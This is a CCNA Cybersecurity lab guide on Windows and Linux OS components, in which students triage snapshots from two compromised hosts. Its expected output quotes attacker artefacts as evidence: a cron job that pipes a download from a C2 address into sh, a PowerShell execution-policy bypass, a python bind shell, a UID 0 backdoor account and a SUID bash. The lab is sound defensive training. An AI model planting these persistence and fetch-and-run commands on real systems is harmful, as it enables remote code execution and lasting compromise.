# Lab 03-02 — Operating System Components for Analysts: Windows and Linux

| Item | Value |
|---|---|
| Lab ID | `ccnacbr-lab-03-02-os-components-windows-linux` |
| Track / Module | Security — CCNA Cybersecurity — [03 Host-Based Analysis](../../README.md) |
| Level | 1 Fundamentals |
| Difficulty | Intermediate |
| Estimated time | 180 minutes |
| Platforms | VirtualBox, VMware Workstation, Hyper-V |
| Requirements | Ubuntu 24.04 + Python 3; optional Windows 11 evaluation with Sysinternals (all free) |
| Exam mapping | CCNA Cybersecurity 200-201 v1.2 — 3.2, 3.5 |
| Validation status | Static review — `os_triage.py` and the Linux `/proc` exercise were run here (section 10 is real output); the Windows commands were not run |

## 1. Objective

- Identify Windows components in evidence: processes and their normal parents, services, registry hives and Run keys, scheduled tasks, WMI, PowerShell, user sessions.
- Identify Linux components: init/systemd units, daemons, process tree, `/proc`, users and UIDs, cron, listening sockets, SUID files.
- Read command-line output (`ps`, `ss`, `systemctl`, `crontab`, `/proc`, `tasklist`, `Get-CimInstance`) and spot what does not belong.

**Success criteria (measurable):** every finding printed by `os_triage.py` explained with the OS component involved and whether it is
malicious, suspicious or benign (one rule fires on a legitimate process — find it); the deleted-binary exercise reproduced with
`/proc/<pid>/exe` showing `(deleted)`.

## 2. Scenario

Two hosts were flagged by the SOC: workstation WS07 (user sam) and Linux web server WEB02. The incident responder sent you their
triage snapshots. Before anyone reimages the machines, the lead wants a list of every component that was tampered with.

## 3. Required Devices

| Device | Role | Suggested image | Free option | Qty |
|---|---|---|---|---|
| LNX1 | Analyst VM; live Linux exercise | Ubuntu 24.04 | Yes | 1 |
| CL1 (optional) | Live Windows commands | Windows 11 Enterprise evaluation + Sysinternals | Yes (90 days) | 1 |

## 4. Topology

```mermaid
flowchart LR
    SNAP["Snapshots from WS07 and WEB02<br/>(data/)"] --> LNX1["LNX1 analyst VM<br/>os_triage.py"]
    CL1["CL1 (optional)<br/>Process Explorer, Autoruns"] --- LNX1
```

## 5. IP Addressing Table

| Device | Address |
|---|---|
| LNX1 | 10.20.10.31/16 |
| CL1 | 10.20.10.21/16 |
| (in the data) C2 host | 203.0.113.50 |

## 6. VLAN Table

Not applicable.

## 7. Configuration Files

| File | Content |
|---|---|
| [data/win-ws07-processes.csv](data/win-ws07-processes.csv) | Process list with parent, path, user, session, signature, command line |
| [data/win-ws07-autoruns.csv](data/win-ws07-autoruns.csv) | Run keys, services and scheduled tasks |
| [data/lnx-web02-ps.txt](data/lnx-web02-ps.txt) | `ps` with the executable path of each process |
| [data/lnx-web02-misc.txt](data/lnx-web02-misc.txt) | `ss -tlnp`, `/etc/passwd`, services, a unit file, a crontab, SUID files |
| [scripts/os_triage.py](scripts/os_triage.py) | Rule-based triage (W1–W6, L1–L6) |

## 8. Implementation Steps

**Task 1 — Windows process tree (3.2).** Open `data/win-ws07-processes.csv`. Draw the tree from `System` down. Write next to each
core process its normal parent and path: smss.exe ← System; csrss.exe and wininit.exe ← smss (exits, so parent missing);
services.exe and lsass.exe ← wininit.exe; svchost.exe ← services.exe; explorer.exe ← userinit (exits). Mark every deviation.

**Task 2 — Windows persistence components.** Open `data/win-ws07-autoruns.csv`. Which hive does each Run key live in (HKLM vs HKCU — machine vs user)?
Where are services defined in the registry? Which scheduled task runs a script from a temp folder?

**Task 3 — Linux process tree and /proc (3.2).** Open `data/lnx-web02-ps.txt`. Which processes are children of nginx, and why is a
shell under `www-data` a classic web-shell sign? What does `(deleted)` after an executable path mean?

**Task 4 — Linux accounts, sockets, units, cron, SUID.** Read `data/lnx-web02-misc.txt`: which line in `/etc/passwd` creates a second root?
What listens on 31337 and which process owns it? Which systemd unit pretends to be a system service? What does the www-data crontab do?

**Task 5 — Automate (3.5).** `python3 scripts/os_triage.py data`. Compare with your manual findings. One finding is a legitimate
process flagged only because a fake one exists — which?

**Task 6 — Reproduce the deleted-binary trick on LNX1.**

```bash
cp /bin/sleep /tmp/kworker-upd && /tmp/kworker-upd 300 &
P=$!; rm /tmp/kworker-upd
ls -l /proc/$P/exe; grep -E '^(Name|PPid|Uid)' /proc/$P/status; tr '\0' ' ' < /proc/$P/cmdline; echo
sudo cp /proc/$P/exe /tmp/recovered-sleep && sha256sum /bin/sleep /tmp/recovered-sleep   # recover the "deleted" file
kill $P
```

**Task 7 — Optional live Windows (CL1).** In PowerShell:
`Get-CimInstance Win32_Process | Select-Object ProcessId,ParentProcessId,Name,ExecutablePath,CommandLine | Sort-Object ParentProcessId`,
`Get-ItemProperty HKCU:\Software\Microsoft\Windows\CurrentVersion\Run`, `Get-ScheduledTask | Where-Object TaskPath -eq '\'`,
`Get-Service | Where-Object Status -eq Running`. Open Autoruns and hide Microsoft entries. Record what a clean VM looks like.

## 9. Verification

| Check | Pass condition |
|---|---|
| Windows tree | Fake `svchost.exe` (AppData, parent explorer) and fake `lsass.exe` (Temp, parent services, unsigned) identified; WMI → cmd chain noted |
| Windows persistence | HKCU Run `WinUpdateSvc`, service `LsaHelper`, task `\GoogleUpdateTaskMachineUA` |
| Linux | web shell chain nginx → sh → python3 on 31337; deleted binary as `dbus-org.service`; UID 0 `sysbackup`; www-data cron; SUID bash in `/var/tmp/.sb` |
| False positive | W3 on pid 716 (the real lsass.exe) explained |
| Live | `/proc/<pid>/exe` shows `(deleted)` and the recovered file hash equals `/bin/sleep` |

## 10. Expected Output

As run here:

```text
$ python3 scripts/os_triage.py data
== Windows WS07
W3 pid   716 lsass.exe is one of 2 instances
W1 pid  4410 svchost.exe runs from C:\Users\sam\AppData\Roaming\svchost.exe
W2 pid  4410 svchost.exe parent is explorer.exe (expected services.exe)
W1 pid  4588 lsass.exe runs from C:\Windows\Temp\lsass.exe
W2 pid  4588 lsass.exe parent is services.exe (expected wininit.exe)
W3 pid  4588 lsass.exe is one of 2 instances
W5 pid  5020 powershell.exe -ep bypass -file C:\Users\sam\AppData\Local\Temp\u.ps1
W6 pid  5230 cmd.exe spawned by WmiPrvSE.exe: cmd.exe /c whoami > C:\Windows\Temp\o.txt
W4 HKCU\Software\Microsoft\Windows\CurrentVersion\Run WinUpdateSvc -> C:\Users\sam\AppData\Roaming\svchost.exe -k netsvcs
W4 HKLM\SYSTEM\CurrentControlSet\Services LsaHelper -> C:\Windows\Temp\lsass.exe
W4 ScheduledTask \GoogleUpdateTaskMachineUA -> C:\Users\sam\AppData\Local\Temp\u.ps1
== Linux WEB02
L2 pid  2210 sh under web server user (parent nginx 731)
L2 pid  2214 python3 under web server user (parent sh 2210)
L1 pid  3301 kworker-upd exe=/tmp/.x/kworker-upd (deleted) user=root
L4 listener: LISTEN 0 5     0.0.0.0:31337  0.0.0.0:*  users:(("python3",pid=2214,fd=3))
L3 UID 0 account: sysbackup:x:0:0::/var/tmp/.sb:/bin/bash
L5 systemctl cat dbus-org.service: ExecStart=/tmp/.x/kworker-upd
L5 crontab -l -u www-data: */10 * * * * /bin/sh -c 'curl -s http://203.0.113.50/k | sh'
L6 SUID in unusual place: /var/tmp/.sb/bash
```

Live `/proc` exercise as run here (paths shortened):

```text
$ ls -l /proc/$P/exe
... /proc/12345/exe -> /tmp/kworker-upd (deleted)
$ grep -E '^(Name|PPid|Uid)' /proc/$P/status
Name:	kworker-upd
PPid:	1
Uid:	0	0	0	0
```

`PPid: 1` appears when the shell that started the process has exited and the process was re-parented to init; from an
interactive shell you will see the shell's PID instead.

## 11. Troubleshooting Scenarios

| Symptom | Cause | Fix |
|---|---|---|
| `cp: cannot open '/proc/<pid>/exe'` | Reading another user's process needs privileges | `sudo` |
| `ss` shows no process names | Not run as root | `sudo ss -tlnp` |
| `Get-CimInstance` shows empty `CommandLine` | Not elevated, or protected process | Run PowerShell as administrator |
| Autoruns shows hundreds of entries | Microsoft entries visible | *Options → Hide Microsoft Entries* |

## 12. Final Solution

WS07: fake `svchost.exe` in AppData persisting through an HKCU Run key; fake `lsass.exe` in `C:\Windows\Temp` installed as service
`LsaHelper` (unsigned, wrong parent); a scheduled task running `u.ps1` with execution-policy bypass; WMI used to run `whoami` (remote
execution indicator). WEB02: web shell (nginx → sh → python3 bind shell on 31337), a deleted binary from `/tmp/.x` kept alive by a fake
`dbus-org.service`, a second UID 0 account, a www-data cron job downloading and piping to `sh`, and a SUID copy of bash. The W3 hit on pid
716 is the genuine `lsass.exe` (correct path, parent wininit.exe, signed).

## 13. Lessons Learned

- "Normal" is specific: known paths, parents, users, instance counts. Learn them for the core processes.
- Names are cheap to fake; paths, parents, signatures and command lines are harder.
- Persistence lives in a handful of OS components: Run keys, services, scheduled tasks, WMI; systemd units, cron, shell profiles, accounts, SUID.
- On Linux, `/proc` lets you inspect — and recover — what is running even if the file is gone.

## 14. Cleanup and Reset

1. LNX1: `kill $P 2>/dev/null; rm -f /tmp/recovered-sleep /tmp/kworker-upd`.
2. CL1: nothing is changed by the optional commands; revert the snapshot if you experimented further.
